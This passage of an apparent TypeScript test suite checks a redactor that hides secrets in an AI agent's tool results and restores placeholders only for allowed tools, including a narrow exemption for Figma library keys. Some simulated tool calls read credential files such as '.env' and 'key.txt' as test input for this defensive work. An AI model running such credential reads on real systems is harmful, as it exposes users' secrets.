  const r = await call($, { tool: 'Write', file_path: '/tmp/x', content: 'y' })
  expect(r.deny).toBe('not allowed here')
})

// F4: the scan floors agree with the detectors.
test('HARD1-F4 a whole result shorter than eight characters is still read for a named password', async ($, on) => {
  tools(on, () => ({ result: 'pw:q9x2' }))
  const r = await call($, { tool: 'Bash', command: 'echo pw:q9x2' })
  expect(String(r.result)).toMatch(TAG)
  expect(String(r.result)).not.toContain('q9x2')
})

test('HARD1-F4 the floor is the shortest detectable text, six characters', async ($, on) => {
  tools(on, () => ({ result: 'pw:a1b' }))
  const r = await call($, { tool: 'Bash', command: 'echo pw:a1b' })
  expect(String(r.result)).toMatch(TAG)
})

test('HARD1-F4 a result that only quotes a placeholder is not counted as a hidden value', async ($, on) => {
  let file = ''
  let notices = 0
  on('ui.notice', () => {
    notices++
    return { value: undefined }
  })
  on('tool.call', (_$: unknown, e: any) => ({ result: e.command === 'cat key.txt' ? `token is ${KEY}` : file }))
  const tag = await placeholderFor($)
  notices = 0
  file = `README: KEY=${tag}`
  const r = await call($, { tool: 'Bash', command: 'cat README.md' })
  expect(String(r.result)).toMatch(/\[REDACTED-LITERAL-[0-9a-f]{8}\]/)
  expect(notices).toBe(0)
})

// G: a long `restoreTools` list of MCP tools. Their results are nested JSON.
const ROUTINE_TOOLS = ['RemoteTrigger', 'mcp__atlassian-mcp__getJiraIssue', 'mcp__atlassian-mcp__searchJiraIssuesUsingJql', 'mcp__atlassian-mcp__addOrEditJiraIssueComment']
const ROUTINE_OPTIONS = { restoreTools: `Bash,Write,Edit,MultiEdit,NotebookEdit,${ROUTINE_TOOLS.join(',')}` }
for (const tool of ROUTINE_TOOLS) {
  test(`HARD1-G ${tool}: a placeholder is restored in its nested input`, { options: ROUTINE_OPTIONS }, async ($, on) => {
    const seen = tools(on, (e) => ({ result: e.command === 'cat key.txt' ? `token is ${KEY}` : { ok: true } }))
    const tag = await placeholderFor($)
    await call($, { tool, inputs: { body: { rows: [{ text: `use ${tag}` }] } } })
    expect(JSON.stringify(seen.at(-1))).toContain(KEY)
  })

  test(`HARD1-G ${tool}: a clean nested result comes back as it was`, { options: ROUTINE_OPTIONS }, async ($, on) => {
    const issue = { key: 'hardening-1', fields: { summary: 'Fix the redactor', status: { name: 'Backlog' }, labels: ['a', 'b'], comment: { comments: [{ id: '1', body: 'looks fine' }] } }, total: 1 }
    tools(on, () => ({ result: issue }))
    const r = await call($, { tool, inputs: {} })
    expect(r).toEqual({ result: issue })
  })

  test(`HARD1-G ${tool}: a secret in a nested result is hidden, the rest kept`, { options: ROUTINE_OPTIONS }, async ($, on) => {
    tools(on, () => ({ result: { items: [{ id: '1', text: `GITHUB_TOKEN=${GITHUB}` }, { id: '2', text: 'fine' }] } }))
    const r: any = await call($, { tool, inputs: {} })
    expect(JSON.stringify(r)).not.toContain(GITHUB)
    expect(r.result.items[1]).toEqual({ id: '2', text: 'fine' })
  })
}

test('HARD1-G a tool outside the list gets the placeholder as written', { options: ROUTINE_OPTIONS }, async ($, on) => {
  const seen = tools(on, (e) => ({ result: e.command === 'cat key.txt' ? `token is ${KEY}` : { ok: true } }))
  const tag = await placeholderFor($)
  await call($, { tool: 'mcp__atlassian-mcp__executeDestructive', inputs: { text: tag } })
  expect(JSON.stringify(seen.at(-1))).not.toContain(KEY)
})

// FIGMA-KEYS: the published library keys in an answer of the Figma search tool stay readable, so an import by key
// works. The exemption is one tool, four field paths and one format; everything around it is scanned as before.
const FIGMA_SEARCH = 'mcp__claude_ai_Figma__search_design_system'
const hex = (seed: number, n = 40): string => {
  let s = ''
  for (let i = 0, x = seed; i < n; i++) {
    x = (x * 48271) % 2147483647
    s += (x % 16).toString(16)
  }
  return s
}
const SET_KEY = hex(11)
const COMPONENT_KEY = hex(22)
const VARIABLE_KEY = hex(33)
const COLLECTION_KEY = hex(44)
const STYLE_KEY = hex(55)
const OTHER_HEX = hex(66)
const FIGMA_KEYS = [SET_KEY, COMPONENT_KEY, VARIABLE_KEY, COLLECTION_KEY, STYLE_KEY]
const figmaAnswer = (): any => ({
  results: [
    {
      entity: 'component',
      query: 'card',
      components: [
        { name: 'Card', libraryName: 'Acme UI', assetId: `StateGroupId:${SET_KEY}/12:34`, componentSetKey: SET_KEY, filePath: 'Cards' },
        { name: 'Badge', libraryName: 'Acme UI', assetId: `SymbolId:${COMPONENT_KEY}/5:6`, componentKey: COMPONENT_KEY, filePath: 'Badges' },
      ],
    },
    { entity: 'variable', query: 'primary', variables: [{ name: 'color/primary', variableSetKey: COLLECTION_KEY, key: VARIABLE_KEY, scopes: ['ALL_FILLS'] }] },
    { entity: 'style', query: 'body', styles: [{ name: 'Body/M', styleType: 'TEXT', key: STYLE_KEY }] },
  ],
})
const textBlock = (answer: unknown) => ({ type: 'text', text: typeof answer === 'string' ? answer : JSON.stringify(answer) })

test('FIGMA-KEYS component, variable and style keys in a search answer stay readable', async ($, on) => {
  const result = [textBlock(figmaAnswer())]
  tools(on, () => ({ result }))
  expect(await call($, { tool: FIGMA_SEARCH, queries: [] })).toEqual({ result })
})

test('FIGMA-KEYS an answer that is the text itself, without a block, keeps its keys too', async ($, on) => {
  const result = JSON.stringify(figmaAnswer())
  tools(on, () => ({ result }))
  expect(await call($, { tool: FIGMA_SEARCH, queries: [] })).toEqual({ result })
})

for (const tool of [
  'mcp__claude_ai_Figma__use_figma',
  'mcp__claude_ai_Figma__get_metadata',
  'mcp__claude_ai_Figma__search_design_system_v2',
  'mcp__claude_ai_Figma_2__search_design_system',
  'mcp__figma__search_design_system',
  'mcp__other__mcp__claude_ai_Figma__search_design_system',
  'Bash',
]) {
  test(`FIGMA-KEYS the same answer from ${tool} is hidden`, async ($, on) => {
    tools(on, () => ({ result: [textBlock(figmaAnswer())] }))
    const out = JSON.stringify(await call($, { tool, command: 'cat answer.json' }))
    for (const key of FIGMA_KEYS) expect(out).not.toContain(key)
    expect(out).toMatch(TAG)
  })
}

test('FIGMA-KEYS a real secret in a search answer is hidden, the keys beside it are kept', async ($, on) => {
  const password = 'Zu9' + 'kW4-mB7q'
  const answer = figmaAnswer()
  answer.results[0].components[0].name = `Card ${GITHUB}`
  answer.results[0].components[0].description = `api_key=${OTHER_HEX}`
  answer.results[0].components[1].password = password
  answer.results[1].variables[0].name = `token ${KEY}`
  answer.results[2].styles[0].access_token = hex(77)
  tools(on, () => ({ result: [textBlock(answer), textBlock(`note: secret_key=${hex(88)}`)] }))
  const out = JSON.stringify(await call($, { tool: FIGMA_SEARCH }))
  for (const secret of [GITHUB, OTHER_HEX, password, KEY, hex(77), hex(88)]) expect(out).not.toContain(secret)
  for (const key of FIGMA_KEYS) expect(out).toContain(key)
})

for (const [what, value] of [
  ['a vendor token', GITHUB],
  ['64 hex characters', hex(99, 64)],
  ['39 hex characters', hex(99, 39)],
  ['upper-case hex', hex(99).toUpperCase()],
  ['40 mixed characters', body(37)],
  ['a key with a prefix', `lk-${hex(99)}`],
]) {
  test(`FIGMA-KEYS ${what} in a key field is hidden`, async ($, on) => {
    const answer = { results: [{ components: [{ componentKey: value, componentSetKey: value }], variables: [{ key: value, variableSetKey: value }], styles: [{ key: value }] }] }
    tools(on, () => ({ result: [textBlock(answer)] }))
    const out = JSON.stringify(await call($, { tool: FIGMA_SEARCH }))
    expect(out).not.toContain(value)
    expect(out).toMatch(TAG)
  })
}

const oneVariable = JSON.stringify({ results: [{ variables: [{ key: OTHER_HEX }] }] })
for (const [what, answer] of [
  ['another field of a component', { results: [{ components: [{ libraryKey: OTHER_HEX }] }] }],
  ['a field of another asset type', { results: [{ components: [{ key: OTHER_HEX }], variables: [{ componentKey: OTHER_HEX }], styles: [{ variableSetKey: OTHER_HEX }] }] }],
  ['an unknown asset list', { results: [{ comments: [{ key: OTHER_HEX }] }] }],
  ['a deeper level', { results: [{ variables: [{ meta: { key: OTHER_HEX } }] }] }],
  ['the top level', { key: OTHER_HEX, variables: [{ key: OTHER_HEX }] }],
  ['JSON inside a name', { results: [{ components: [{ name: oneVariable }] }] }],
  ['broken JSON', oneVariable.slice(0, -1)],
  ['JSON with text behind it', `${oneVariable} done`],
  ['the first of two equal names', `{"results":[{"variables":[{"key":"${OTHER_HEX}","key":"${VARIABLE_KEY}"}]}]}`],
] as [string, unknown][]) {
  test(`FIGMA-KEYS a key in ${what} is hidden`, async ($, on) => {
    tools(on, () => ({ result: [textBlock(answer)] }))
    const out = JSON.stringify(await call($, { tool: FIGMA_SEARCH }))
    expect(out).not.toContain(OTHER_HEX)
    expect(out).toMatch(TAG)
  })
}

for (const [what, result] of [
  ['a structured answer', { results: [{ components: [{ name: 'Card', text: oneVariable }] }] }],
  ['a field inside a block', [{ ...textBlock(figmaAnswer()), meta: { text: oneVariable } }]],
  ['a block of another type', [{ type: 'resource', text: oneVariable }]],
  ['a nested list of blocks', [[textBlock(oneVariable)]]],
] as [string, unknown][]) {
  test(`FIGMA-KEYS text in ${what} is not read for keys`, async ($, on) => {
    tools(on, () => ({ result }))
    const out = JSON.stringify(await call($, { tool: FIGMA_SEARCH }))
    expect(out).not.toContain(OTHER_HEX)
    expect(out).toMatch(TAG)
  })
}

test('FIGMA-KEYS an error answer gets no exemption', async ($, on) => {
  const text = JSON.stringify(figmaAnswer())
  tools(on, () => ({ isError: true, result: [textBlock(text)], text }))
  const out = JSON.stringify(await call($, { tool: FIGMA_SEARCH }))
  for (const key of FIGMA_KEYS) expect(out).not.toContain(key)
  expect(out).toMatch(TAG)
})

// The second value counts up for half its length, so the echo rule does not hide it again on its own.
for (const value of [OTHER_HEX, '0123456789abcdef'.repeat(3).slice(0, 40)]) {
  test(`FIGMA-KEYS a value hidden before as a secret stays hidden in a key field (${value.slice(0, 4)})`, async ($, on) => {
    const answer = figmaAnswer()
    answer.results[1].variables[0].key = value
    tools(on, (e) => ({ result: e.tool === 'Bash' ? `API_KEY=${value}` : [textBlock(answer)] }))
    expect(JSON.stringify(await call($, { tool: 'Bash', command: 'cat .env' }))).not.toContain(value)
    const out = JSON.stringify(await call($, { tool: FIGMA_SEARCH }))
    expect(out).not.toContain(value)
    expect(out).toContain(STYLE_KEY)
  })
}

test('FIGMA-KEYS the exemption ends with the answer: the same value is hidden in a later result', async ($, on) => {
  tools(on, (e) => ({ result: e.tool === 'Bash' ? `API_KEY=${VARIABLE_KEY}` : [textBlock(figmaAnswer())] }))
  expect(JSON.stringify(await call($, { tool: FIGMA_SEARCH }))).toContain(VARIABLE_KEY)
  expect(JSON.stringify(await call($, { tool: 'Bash', command: 'cat .env' }))).not.toContain(VARIABLE_KEY)
})

test('FIGMA-KEYS a placeholder in the input of use_figma stays a placeholder', async ($, on) => {
  const seen = tools(on, (e) => ({ result: e.command === 'cat key.txt' ? `token is ${KEY}` : 'ok' }))
  const tag = await placeholderFor($)
  await call($, { tool: 'mcp__claude_ai_Figma__use_figma', code: `return "${tag}"` })
  expect(seen.at(-1).code).toBe(`return "${tag}"`)
})

test('FIGMA-KEYS an answer too large to scan is withheld', async ($, on) => {
  const answer = figmaAnswer()
  answer.results[0].components[0].description = 'x '.repeat(8_100_000)
  tools(on, () => ({ result: [textBlock(answer)] }))
  const r = await call($, { tool: FIGMA_SEARCH })
  expect(r.deny).toContain('its result was withheld')
  expect(r.result).toBe(undefined)
})
